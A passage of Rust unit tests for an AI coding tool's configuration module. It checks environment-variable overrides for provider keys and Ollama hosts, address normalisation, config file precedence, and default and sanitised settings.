                .api_key,
            Some("test-anthropic-key".to_string())
        );

        assert!(config_with_env.providers.openai.is_some());
        assert_eq!(
            config_with_env.providers.openai.as_ref().unwrap().api_key,
            Some("test-openai-key".to_string())
        );

        // Clean up
        std::env::remove_var("ANTHROPIC_API_KEY");
        std::env::remove_var("OPENAI_API_KEY");
    }

    #[test]
    fn test_ollama_config_from_env() {
        // Both OLLAMA_HOST-precedence and the OLLAMA_BASE_URL fallback are
        // exercised in a single test (rather than two separate #[test] fns)
        // because Rust runs tests in parallel by default and env vars are
        // process-global - two tests toggling OLLAMA_HOST/OLLAMA_BASE_URL
        // concurrently would race each other.
        std::env::remove_var("OLLAMA_HOST");
        std::env::remove_var("OLLAMA_BASE_URL");
        std::env::remove_var("OLLAMA_MODEL");

        std::env::set_var("OLLAMA_HOST", "http://ollama-box:11434");
        std::env::set_var("OLLAMA_MODEL", "qwen2.5-coder:7b");

        let config_with_env = Config::apply_env_overrides(Config::default()).unwrap();
        let ollama = config_with_env
            .providers
            .ollama
            .as_ref()
            .expect("OLLAMA_HOST should populate providers.ollama");
        assert_eq!(ollama.host, "http://ollama-box:11434");
        assert_eq!(ollama.default_model, Some("qwen2.5-coder:7b".to_string()));

        std::env::remove_var("OLLAMA_HOST");
        std::env::remove_var("OLLAMA_MODEL");

        // OLLAMA_BASE_URL is accepted when OLLAMA_HOST isn't set, for
        // consistency with OPENAI_BASE_URL/QWEN_BASE_URL.
        std::env::set_var("OLLAMA_BASE_URL", "http://remote-ollama:11434");
        let config_with_env = Config::apply_env_overrides(Config::default()).unwrap();
        assert_eq!(
            config_with_env.providers.ollama.as_ref().unwrap().host,
            "http://remote-ollama:11434"
        );

        std::env::remove_var("OLLAMA_BASE_URL");

        // Regression: without a scheme, the provider silently used the default
        // server instead of this one.
        std::env::set_var("OLLAMA_HOST", "127.0.0.1:11435");
        let config_with_env = Config::apply_env_overrides(Config::default()).unwrap();
        assert_eq!(
            config_with_env.providers.ollama.as_ref().unwrap().host,
            "http://127.0.0.1:11435"
        );
        assert!(config_with_env.validate().is_ok());

        std::env::remove_var("OLLAMA_HOST");
    }

    #[test]
    fn ollama_addresses_are_read_as_ollama_reads_them() {
        for (host, url) in [
            ("127.0.0.1:11435", "http://127.0.0.1:11435"),
            ("localhost:11434", "http://localhost:11434"),
            ("ollama-box", "http://ollama-box:11434"),
            ("box:80", "http://box:80"),
            (":11435", "http://127.0.0.1:11435"),
            ("", "http://127.0.0.1:11434"),
            (" \"box:1234\" ", "http://box:1234"),
            ("0.0.0.0", "http://127.0.0.1:11434"),
            ("http://0.0.0.0:11435", "http://127.0.0.1:11435"),
            ("[::1]:11435", "http://[::1]:11435"),
            ("[::]", "http://[::1]:11434"),
            ("::", "http://[::1]:11434"),
            ("::1", "http://[::1]:11434"),
            ("fe80::1", "http://[fe80::1]:11434"),
            ("::1:11435", "http://[::1]:11435"),
            // A URL stays as it is.
            ("http://box:11434", "http://box:11434"),
            ("https://box/ollama", "https://box/ollama"),
        ] {
            assert_eq!(ollama_host_url(host).as_deref(), Some(url), "{host:?}");
        }
        for host in ["not a url", "box:port", "http://", "ftp://box"] {
            assert_eq!(ollama_host_url(host), None, "{host:?}");
        }
    }

    #[test]
    fn an_unreadable_ollama_address_is_refused() {
        let mut config = Config::default();
        config.providers.ollama = Some(OllamaProviderConfig {
            host: "not a url".to_string(),
            ..Default::default()
        });
        let error = config.validate().unwrap_err().to_string();
        assert!(
            error.contains("not a url") && error.contains("OLLAMA_HOST"),
            "{error}"
        );
        // A provider that is off is not looked at.
        config.providers.ollama.as_mut().unwrap().enabled = false;
        assert!(config.validate().is_ok());
    }

    #[test]
    fn test_ollama_provider_config_default() {
        let cfg = OllamaProviderConfig::default();
        assert!(cfg.enabled);
        assert_eq!(cfg.host, "http://localhost:11434");
        assert_eq!(cfg.default_model, None);
        assert_eq!(cfg.keep_alive, None);
        assert_eq!(cfg.num_ctx, None);
    }

    #[test]
    fn from_files_reads_the_first_user_file_and_names_the_other() {
        let dir = tempfile::tempdir().unwrap();
        let candidates = user_config_candidates(Some(dir.path().into()), None);
        std::fs::create_dir_all(dir.path().join("crustly")).unwrap();
        let level = |path: &Path, level: &str| {
            std::fs::write(path, format!("[logging]\nlevel = \"{level}\"\n")).unwrap()
        };
        let load = |local: PathBuf| Config::from_files(&candidates, None, local).unwrap();
        let nothing = dir.path().join("none.toml");

        let config = load(nothing.clone());
        assert!(config.origin.files.is_empty());

        // The name of the old guides, alone (issue #154).
        level(&candidates[1], "warn");
        let config = load(nothing.clone());
        assert_eq!(config.logging.level, "warn");
        assert_eq!(config.origin.files, candidates[1..]);
        assert!(config.ignored_keys.is_empty());

        // The same file as `./crustly.toml` is not read a second time.
        assert_eq!(load(candidates[1].clone()).origin.files, candidates[1..]);

        level(&candidates[0], "error");
        let config = load(nothing);
        assert_eq!(config.logging.level, "error");
        assert_eq!(config.origin.files, candidates[..1]);
        assert_eq!(config.ignored_keys.len(), 1);
        assert!(config.ignored_keys[0].contains("crustly.toml is not read"));

        // Read as the local file, it is not reported.
        let config = load(candidates[1].clone());
        assert_eq!(config.logging.level, "warn");
        assert_eq!(config.origin.files, candidates);
        assert!(config.ignored_keys.is_empty());
    }

    #[test]
    fn user_config_candidates_prefer_config_toml_in_the_platform_directory() {
        let expected = [
            "/platform/crustly/config.toml",
            "/platform/crustly/crustly.toml",
            "/home/.config/crustly/config.toml",
            "/home/.config/crustly/crustly.toml",
        ]
        .map(PathBuf::from);
        let dot_config = Some(PathBuf::from("/home/.config"));
        assert_eq!(
            user_config_candidates(Some("/platform".into()), dot_config.clone()),
            expected
        );
        // macOS with XDG-like settings: the same directory is listed once.
        assert_eq!(
            user_config_candidates(dot_config.clone(), dot_config),
            expected[2..]
        );
    }

    #[test]
    fn test_local_config_path() {
        let path = Config::local_config_path();
        assert_eq!(path, PathBuf::from("./crustly.toml"));
    }

    #[test]
    fn test_debug_config_default() {
        let debug = DebugConfig::default();
        assert!(!debug.debug_lsp);
        assert!(!debug.profiling);
    }

    #[test]
    fn test_provider_configs_default() {
        let providers = ProviderConfigs::default();
        assert!(providers.anthropic.is_none());
        assert!(providers.openai.is_none());
        assert!(providers.gemini.is_none());
        assert!(providers.bedrock.is_none());
        assert!(providers.azure.is_none());
        assert!(providers.vertex.is_none());
    }

    #[test]
    fn test_database_config_default() {
        let db_config = DatabaseConfig::default();
        assert!(!db_config.path.as_os_str().is_empty());
    }

    #[test]
    fn test_logging_config_default() {
        let logging = LoggingConfig::default();
        assert_eq!(logging.level, "info");
        assert!(logging.file.is_none());
    }

    #[test]
    fn memory_keys_default_when_absent() {
        // An existing [memory] section written before long-term memory
        // must still load, with the new keys at their defaults.
        let memory: MemoryConfig = toml::from_str("project_notes = true").unwrap();
        assert!(memory.long_term);
        assert_eq!(memory.recall_max_tokens, 800);
        assert_eq!(memory.pinned_min_importance, 4);
        assert!(memory.recent_work);
    }

    #[test]
    fn memory_sanitized_restores_defaults_for_out_of_range_values() {
        let memory = MemoryConfig {
            pinned_min_importance: 9,
            recall_max_tokens: 0,
            ..MemoryConfig::default()
        }
        .sanitized();
        assert_eq!(memory.pinned_min_importance, 4);
        assert_eq!(memory.recall_max_tokens, 800);
    }

    #[test]
    fn memory_sanitized_keeps_valid_values() {
        let memory = MemoryConfig {
            pinned_min_importance: 2,
            recall_max_tokens: 1200,
            ..MemoryConfig::default()
        }
        .sanitized();
        assert_eq!(memory.pinned_min_importance, 2);
        assert_eq!(memory.recall_max_tokens, 1200);
    }
}
